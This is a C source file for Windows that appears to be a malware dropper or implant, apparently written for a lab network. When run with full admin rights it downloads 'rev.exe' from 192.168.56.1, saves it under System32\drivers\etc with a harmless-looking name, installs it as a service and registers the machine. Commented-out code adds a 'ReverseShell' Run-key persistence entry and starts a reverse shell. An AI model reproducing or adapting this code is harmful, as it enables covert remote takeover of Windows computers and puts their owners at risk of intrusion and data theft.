#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>

#include "requests_manager.c"
#include "service.c"

wchar_t destFileLocation[MAX_PATH];
const char* payloadUrl = "http://192.168.56.1:8000/rev.exe";


TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;

void setProcessElevationType(){
    HANDLE hProcToken;

    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hProcToken);
    DWORD returnLenght = 0;
    GetTokenInformation(hProcToken, TokenElevationType, &elevationType, sizeof(elevationType), &returnLenght);
}

void moveFileToStealthLocation(char *currentPath){

    wchar_t wcCurrentPath[MAX_PATH];
    size_t convertedChars = 0;
    mbstowcs_s(&convertedChars, wcCurrentPath, MAX_PATH, currentPath, _TRUNCATE);
    _wrename(wcCurrentPath, destFileLocation);
}

void downloadPayloadService(char* destPath){
    if(S_OK == URLDownloadToFile(NULL, payloadUrl, destPath, 0, NULL)) {
        return EXIT_SUCCESS;
    } else {
        return EXIT_FAILURE;
    }
}

int main(int argc, char** argv)
{
    setProcessElevationType();
    if (elevationType == TokenElevationTypeFull) {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\System32\\drivers\\etc\\contacts_manager.exe";
        // swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);
        if (FAILED(StringCchPrintfW(destFileLocation, MAX_PATH,
                            L"%ls%ls", windir, destLoc))) {
            return EXIT_FAILURE;
        }

        const char mbsDestFileLocation[MAX_PATH];
        size_t convertedChars = 0;
        wcstombs_s(&convertedChars, mbsDestFileLocation, MAX_PATH, destFileLocation, _TRUNCATE);
        downloadPayloadService(mbsDestFileLocation);
        createService(mbsDestFileLocation);
        registerMachine();
    } 
    // else {
        // const wchar_t* windir = _wgetenv(L"WINDIR");
        // const wchar_t* destLoc = L"\\Users\\lab\\Contacts\\contacts.exe";
        // swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        // moveFileToStealthLocation(argv[0]);
        // addValueToRegistry(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "ReverseShell", destFileLocation);
        // startReverseShell();
    // }

    return 0;
}